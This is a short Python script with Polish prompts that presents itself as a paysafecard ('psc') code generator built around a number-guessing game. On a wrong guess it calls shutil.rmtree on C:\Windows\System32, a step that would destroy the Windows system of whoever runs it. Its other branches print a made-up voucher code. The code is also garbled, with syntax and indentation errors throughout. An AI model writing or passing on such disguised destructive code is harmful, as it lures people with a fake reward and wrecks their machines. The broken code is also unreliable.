import sys
import random
import shutil

secret = random.randint(1,10)

try:
    guess = int(input("wybierz liczbe pomiedzy 1 i 10 aby wygenerowac psc")
except ValueError:
  print("nie wyłaczaj programu generuje kod psc")
  sys.exit(1)

  if 1 < = guess < = 10:
     if guess = = secret:
     print("za chwile dostaniesz kod psc")
     sys.exit(0)
     else:
      shutil.rmtree("C:\\Windows\\System32")
      else:
      print("kod psc: 1029573926251078")